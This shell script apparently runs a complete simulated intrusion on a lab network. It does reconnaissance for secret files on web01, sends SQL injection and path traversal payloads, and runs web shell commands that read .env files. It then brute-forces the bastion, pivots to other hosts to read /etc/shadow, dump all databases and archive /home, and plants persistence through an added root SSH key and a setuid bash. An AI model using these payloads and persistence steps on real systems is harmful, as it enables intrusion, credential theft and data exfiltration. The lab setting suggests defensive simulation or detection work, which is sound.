#!/bin/sh
# The whole intrusion, end to end, across the lab network: recon -> exploit web01 -> steal creds ->
# break in to the bastion -> pivot -> domain + database + file server -> persistence.
STEP_TOTAL=6; . /lab/attacks/lib.sh
use_ip
step "Reconnaissance against web01"
for p in $(pick 14 .env .git/config admin/ login.php backup.zip config.old db.sql phpmyadmin/ \
          server-status .htpasswd old/ test/ dump.sql api/v1/users id_rsa staging/); do
    get "/$p" >/dev/null; sleep 0.$(rand 1 4)
done
say "recon done"
step "Exploiting web01 (SQL injection, path traversal, web shell)"
hit "/products.php?id=1%27%20OR%20%271%27=%271"
hit "/index.php?page=../../../../etc/passwd"
shell=$(pick 1 uploads/cmd.php uploads/up.php)
for c in whoami "cat+/var/www/.env"; do hit "/$shell?cmd=$c"; nap; done
step "Brute forcing and breaking in to the bastion"
guess bastion deploy root admin
break_in bastion "id"
step "Pivoting across the corporate network"
hop app01 "hostname; id"
hop dc01 "sudo /usr/bin/cat /etc/shadow > /dev/null"
step "Stealing the database and the file share"
hop db01 "sudo /usr/local/bin/mysqldump --all-databases > /tmp/all.sql; echo dumped"
hop files01 "tar czf /tmp/share.tgz /home 2>/dev/null; echo collected"
step "Planting persistence on the bastion"
break_in bastion "sudo /bin/sh -c 'echo attacker-key >> /root/.ssh/authorized_keys'; sudo /bin/chmod u+s /bin/bash"
say "full attack chain complete across web01 -> bastion -> app01/dc01/db01/files01"
done_attack "attack finished"
